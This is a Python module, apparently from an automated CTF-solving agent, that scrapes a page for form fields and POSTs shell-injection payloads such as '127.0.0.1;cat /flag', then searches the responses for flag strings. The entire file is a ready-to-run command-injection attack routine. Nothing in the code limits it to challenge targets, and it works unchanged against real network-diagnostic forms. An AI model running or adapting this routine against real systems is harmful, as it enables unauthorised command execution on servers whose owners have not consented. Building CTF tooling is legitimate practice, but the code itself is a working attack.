"""Generic command-injection playbook for CTF-style ping/cmd forms.

It only runs when the page exposes a form/input (name=target/ip/host/cmd...)
and returns a flag found in the command output.  This is the same class of
engine-assisted shortcut as sqlmap/nuclei, not a target-specific branch.
"""
from __future__ import annotations

import re
from typing import Any
from urllib.parse import quote

FLAG_RE = re.compile(r"(?i)\b(?:flag|ctf\d*|dasctf|ctf2)\{[^}\r\n]{1,200}\}")
INPUT_RE = re.compile(r"<(?:input|textarea)[^>]+name=[\"']([^\"']+)[\"']", re.I)
PAYLOADS = [
    "127.0.0.1|cat /flag",
    "127.0.0.1;cat /flag",
    "127.0.0.1&&cat /flag",
    "127.0.0.1`cat /flag`",
    "127.0.0.1|cat /flag.txt",
]


async def hunt_command_injection(
    base_url: str,
    execute_tool,
    *,
    user_id: int,
    task_id: str,
    event_bus: Any = None,
    seed: dict | None = None,
) -> dict:
    base = base_url if base_url.endswith("/") else base_url + "/"

    def emit(payload: dict) -> None:
        if event_bus is not None:
            try:
                event_bus.emit(payload)
            except Exception:  # noqa: BLE001
                pass

    async def call(method: str, url: str, body: str = "", headers: dict | None = None) -> dict:
        try:
            return await execute_tool(
                "http_request",
                {"method": method, "url": url, "body": body,
                 "bodyEncoding": "raw", "headers": headers or {},
                 "followRedirects": True, "timeout": 12},
                user_id=user_id, task_id=task_id,
            )
        except Exception as exc:  # noqa: BLE001
            return {"error": f"{type(exc).__name__}: {exc}"}

    root = seed if isinstance(seed, dict) and seed.get("body") is not None else await call("GET", base)
    body = str(root.get("body") or "")
    names = [n for n in INPUT_RE.findall(body)
             if n.lower() not in ("submit", "button", "action", "method")]
    if not names:
        return {"found": False, "skipped": "页面无输入表单"}
    name = names[0]
    emit({"type": "thinking", "agent": "command_hunter", "phase": "audit",
          "content": f"检测到输入参数 `{name}`，尝试命令注入基线 payload"})

    for payload in PAYLOADS:
        form = f"{name}={quote(payload, safe='')}"
        rr = await call(
            "POST", base, body=form,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
        )
        text = str(rr.get("body") or "")
        emit({"type": "thinking", "agent": "command_hunter", "phase": "probe",
              "content": f"POST {name}={payload} -> status={rr.get('status')} len={len(text)}"})
        m = FLAG_RE.search(text)
        if m:
            flag = m.group(0)
            emit({"type": "objective_hit", "kind": "flag", "value": flag, "path": "/"})
            return {"found": True, "flag": flag, "method": "command_injection",
                    "param": name, "payload": payload}

    return {"found": False, "method": "command_injection", "param": name,
            "reason": "payload 未命中 flag"}
